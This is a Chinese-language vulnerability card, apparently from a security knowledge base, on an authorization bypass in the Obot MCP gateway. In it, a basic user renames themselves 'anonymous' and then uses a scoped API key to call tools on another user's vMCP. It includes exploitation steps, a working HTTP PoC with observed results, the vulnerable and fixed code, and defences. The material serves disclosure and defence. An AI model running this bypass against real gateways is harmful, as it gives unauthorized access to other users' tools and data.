---
id: ai-security-mcp-security-anonymous-username-sentinel-authz-bypass
title: Obot MCP 网关用户名哨兵授权绕过（CVE-2026-145654）：低权限用户把 username 改成 anonymous 后，API key 主体名被误判为未认证，跳过 ownership/ACR/vMCP profile/key scope 检查，可调用他人 vMCP 上的 MCP 工具
type: scenario
domain: ai-security
path: ai-security/mcp-security
technique: mutable-username-anonymous-sentinel-mcp-authz-bypass
tags:
- ai-security
- mcp
- mcp-security
- mcp-gateway
- authorization-bypass
- idor
- username
- api-key
- cve-2026-145654
cve:
- CVE-2026-145654
severity: critical
confidence: high
status: verified
affected_versions: 0.21.1 至 0.28.1（GHSA 版本范围）；0.28.2 修复
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1550
  verified_at: '2026-12-25T21:10:55+08:00'
  notes: 已对照原文与截图核对：checkMCPID 的 user.GetName()==anonymous 哨兵、PATCH /api/me 改用户名、API key 主体名现取 users.username、ownership/ACR/profile/key scope 四层被跳过、0.28.1 实测 403→200 与 echo:scopeB、0.28.2 组判断并删除改名写入口、变体矩阵与探针 BYPASS 均一致；CVE-2026-145654 与受影响 0.21.1 至 0.28.1（GHSA 版本范围）、0.28.2 修复为原文明确表述，affected_versions 保留。
url: /docs/ai-security/mcp-security/ai-security-mcp-security-anonymous-username-sentinel-authz-bypass/
draft: false
kb_aliases:
- CVE-2026-145654
- Obot anonymous 用户名绕过
- Obot MCP 网关授权绕过
- checkMCPID anonymous
- 用户名哨兵 anonymous
- users.username 主体名
- API key 主体名绕过
- MCP 网关越权
- 改用户名越权
- mcp-connect 授权绕过
---

## 一句话结论

Obot 0.21.1 至 0.28.1 的 MCP 网关授权函数 `checkMCPID` 把 `user.GetName() == "anonymous"` 当作"未认证"哨兵：任何已登录的低权限用户（basic 角色即可）调用 `PATCH /api/me` 把自己的 `username` 改成 `anonymous`（只要没被占用），而 API key 认证器每次请求都从 `users.username` 现取主体名，于是 `/mcp-connect/{mcp_id}` 命中早退分支直接 `return true`，跳过 MCP server ownership、catalog 级 access control rule、vMCP profile 和 API key 的 `authorized_mcp_ids` scope 检查，用只签给 vMCP A 的同一把 key 即可对 vMCP B 完成 `initialize`/`tools/list`/`tools/call`（原文返回 `echo:scopeB`）；0.28.2 把名字判断换成 `UnauthenticatedGroup` 组判断，并删除 `UpdateUser` 里改用户名的写入口。

## 原理

- **读侧：授权判断用可变用户名当"未认证"哨兵**：`pkg/api/authz/mcpid.go` 的 `checkMCPID` 第一行是 `resources.MCPID == "" || user.GetName() == "anonymous" && strings.HasPrefix(req.URL.Path, "/mcp-connect")`，成立就 `return true, nil`；否则才 `resolveMCPConnection` 再走 `userCanConnectToResolvedMCP`。本意是未认证浏览器访问 `/mcp-connect/...` 不直接 403，放行到 handler 发 `WWW-Authenticate` 触发登录；问题在于它用可变的 `user.GetName()` 判断"未认证"。
- **写侧：用户名可自改、无保留字**：`PATCH /api/me` → `updateUser` → `UpdateUser`（`pkg/gateway/client/user.go`）只检查 SCIM 托管与重名（`username = ? AND deleted_at IS NULL`），没有保留字表，`anonymous` 和普通名字一样被接受并写入 `existingUser.Username`。
- **主体名来自 DB 实时读**：API key 认证器（`pkg/gateway/server/apikey_auth.go`）每次请求调用 `UserByIDWithEffectiveRole` 后构造 `user.DefaultInfo{Name: u.Username, UID: ..., Groups: groups, ...}`——`Name` 来自 `u.Username`，不是 key 里固化的字符串、也不是签发时快照；改名后同一把 key 的下一次请求就带新名字。
- **会话 cookie 路径不同**：Local provider 的 `getState` 返回 `PreferredUsername: user.Email`（不是 `users.username`），所以 cookie 请求改名前后都 403；换成允许用户自选 `preferred_username` 的外部 IdP，cookie 路径会和 API key 一样命中。
- **早退分支跳过四层检查**：MCP server 的 owner 判断、catalog 级 access control rule、vMCP profile 里的 `allowAllComponents` / `allowedComponents`、API key 的 `authorized_mcp_ids` 范围。
- **不是未认证漏洞**：没有 cookie、没有 API key 的请求仍在 handler 层得到 401；这是已认证低权限用户对同租户其他 MCP server 的越权。
- **利用门槛**：必须拿到一个完全空闲的 `anonymous` 用户名；精确匹配、Go 字符串比较区分大小写且没有 trim——`Anonymous`、` anonymous`、`anonymous `、`anonymous\n`、`anonymous@x`、`anon` 都不命中；在允许用户自选用户名的 IdP 或多租户部署里这个条件并不难。
- **为什么日志看不到**：授权器没为早退分支打日志，`PATCH /api/me` 也不记录"用户改名成保留字"；请求从 403 变 200，服务端日志只有一条普通 MCP 请求，要把 `user.GetName()` 和 `users.username` 放一起看或直接比对改名前后同一把 key 的状态码。
- **修复**：0.28.2 把判断改为 `slices.Contains(user.GetGroups(), UnauthenticatedGroup)`（该组只由匿名认证器赋值，登录用户和 API key 属 authenticated 组）；同一提交删除了 `UpdateUser` 里更新 `existingUser.Username` 的整段代码（PATCH 仍 200 但 username 不再变）；还改了 bootstrap、nobody、CLI token 等同类"可变用户名当身份"的判断（bootstrap 改按 auth provider 识别、HasSignedInOwner/用户计数按 identity 排除、nobody 清理按 provider-less identity、CLI 看 `/api/me` 的 status、`BOOTSTRAP_AUTH_PROVIDER`）。

## 触发条件

- 目标使用 Obot 0.21.1 至 0.28.1（GHSA 版本范围；0.28.2 修复）。
- 攻击者有一个可登录的账号（角色不需要高权限，basic 就够），能调用 `PATCH /api/me`，且 `anonymous` 这个用户名未被占用。
- 攻击者手里有 API key（不需要重新签发；认证器每次请求重新读 `users.username`）；普通用户可经 `POST /api/api-keys` 给自己签发，`mcpServerIDs: ["*"]` 创建时不逐项检查。
- 知道一个目标 MCP ID（vMCP、vMCP instance 或 server ID）且本来无权访问它。
- 目标上存在该用户的 vMCP instance（否则授权层放行后代理层报 `VMCPInstance not found`），或攻击者只验证授权层放行。
- 走 API key 路径访问 `/mcp-connect/{id}` 或 `/mcp-connect-composite/{id}`；Local provider 的 cookie 主体名是 email 不命中，除非外部 IdP 允许自选 preferred_username。

## 利用步骤

1. 用低权限账号登录（basic 角色），确认 `/api/me` 的当前 username。
2. 准备 API key：用自己已签发的 key（scope 可只签给 vMCP A）；`POST /api/api-keys` 普通用户即可签发。
3. 如需要，在目标 vMCP 上创建 vMCP instance（`POST /api/vmcp-instances`），让代理层能解析到实例。
4. 改名：`PATCH /api/me`，请求体 `{"username":"anonymous"}`；只要没人占用就返回 200，响应 username 变为 `anonymous`。
5. 用同一把 key POST `/mcp-connect/{B}`，按 MCP streamable-HTTP 依次发 `initialize`、`notifications/initialized`、`tools/list`、`tools/call`。
6. 结果：改名前后同一把 key 对 B 从 403 变 200，`tools/list` 拿到 B 的工具（原文 `echo`），`tools/call` 返回 `echo:scopeB`；对 A 前后均 200 作为 key 本身可用的基线。
7. 修复版 0.28.2：`rename` 仍 200 但响应 username 仍是原 email（`UpdateUser` 不再写 username），B after 仍 403。

## PoC

改名与用同一把 scoped key 访问无权 vMCP：

```http
PATCH /api/me HTTP/1.1
Content-Type: application/json

{"username":"anonymous"}
```

```http
POST /mcp-connect/{B} HTTP/1.1
Authorization: Bearer <只签给 vMCP A 的 API key>
Content-Type: application/json
Accept: application/json, text/event-stream

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"case","version":"1"}}}
```

随后带 `Mcp-Session-Id` 发 `notifications/initialized`、`tools/list`、`tools/call`（`{"name":"echo","arguments":{"text":"scopeB"}}`）。

原文漏洞版 0.28.1 实测：

```
B before: {"initialize": 403, "body": "forbidden"}
rename: 200  {"id":"2", ..., "username":"anonymous", "role":4, ...}
B after:  {"initialize": 200, "tools/list": 200, "tools": ["echo"], "tools/call": 200, "result": "echo:scopeB"}
```

修复版 0.28.2：`rename: 200` 但响应 `"username":"user2@example.com"`，`B after: {"initialize": 403, "body": "forbidden"}`。变体矩阵实测只有精确 `anonymous` 命中（`Anonymous`、前后空格、换行、`anonymous@x`、`anon` 都返回 403）。

关键代码（漏洞版与修复版）：

```go
// 0.28.1 pkg/api/authz/mcpid.go
if resources.MCPID == "" || user.GetName() == "anonymous" && strings.HasPrefix(req.URL.Path, "/mcp-connect") {
    return true, nil
}
// 0.28.2
if resources.MCPID == "" || slices.Contains(user.GetGroups(), UnauthenticatedGroup) && strings.HasPrefix(req.URL.Path, "/mcp-connect") {
    return true, nil
}
```

## 变体与关联

- **用户名变体**：`Anonymous`（大小写）、` anonymous`/`anonymous `（前后空格）、`anonymous\n`（换行）、`anonymous@x`、`anon` 全部不命中——只有精确的 `anonymous` 命中。
- **凭据变体**：API key 路径命中（主体名来自 `users.username`）；Local provider 会话 cookie 不命中（`PreferredUsername` 是 email，且请求还会把 email 回写进 `users.username`）；允许自选 `preferred_username` 的外部 IdP 下 cookie 路径同样命中。
- **同次修复的同类判断**：bootstrap、nobody、CLI token 等同样按可变用户名识别身份的地方一并改掉，说明"可变用户名当身份"是可复用的反模式。
- **修复后**：0.28.2 组判断 + 删除改名写入口；PATCH 仍 200 但 username 不变，即使名字被别处写入，API key 也在 authenticated 组，早退分支不成立。
- **关联卡**：[[ai-security-mcp-security-gateway-prefix-noninjective-first-match-route-hijack]]（MCP 网关层工具路由劫持）、[[ai-security-mcp-security-tool-idor-document-pii-leak]]（MCP 工具对象级鉴权缺失）、[[ai-security-mcp-security-oauth-authz-server-missing-host-check-rebinding]]（MCP 授权服务器问题）。

## 检测与防御

- **升级**：升到 0.28.2 或更高版本是唯一根治办法；确认 `checkMCPID` 已用 `UnauthenticatedGroup` 组判断、`UpdateUser` 不再写 `existingUser.Username`。
- **临时缓解**：反向代理/WAF 拒绝 `PATCH /api/me` 请求体里精确的 `"username":"anonymous"`，同时拒绝 `"username":"bootstrap"` 和 `"username":"nobody"`；这是临时规则，IdP 侧改名路径仍在。
- **限制 API key 签发**：只允许管理员创建 key，或要求 key 显式绑定 MCP ID，不要给普通用户 `mcpServerIDs:["*"]` 的签发能力。
- **审计**：定期查 `users.username IN ('anonymous','bootstrap','nobody')` 的真实用户，发现后立即改名并轮换其 API key；审计 MCP 网关 403→200 变化、同一 API key 访问不同 MCP ID 的记录、`users.username` 改名审计。
- **网络层**：把 `/mcp-connect` 限制在可信客户端网段，降低低权限账号直接打网关的机会。
- **自建授权中间件**：不要复制 `name == "anonymous"` 这种判断，用认证器写入的组或不可变 subject（组、UID、issuer、identity 的 provider 字段）。
- **排查要点**：源码看 `pkg/api/authz/mcpid.go` 的 `checkMCPID` 是否出现 `user.GetName() == "anonymous"`、`pkg/gateway/server/apikey_auth.go` 的 `Name` 是否取自 `u.Username`、`pkg/gateway/client/user.go` 的 `UpdateUser` 是否允许自改用户名；版本看 `obot version` 或镜像 tag；入口为 `/mcp-connect`、`/mcp-connect-composite`、`POST /api/api-keys`、`POST /api/vmcp-instances`。
- **可复用验证思路**：用低权限账号先用 scoped key 访问一个无权目标（应 403），改名 `anonymous` 后用同一把 key 再访问（变 200 即命中），最后恢复原名；原文配套探针工具在漏洞版/修复版/另一实例上分别得到 BYPASS / not observed / BYPASS。
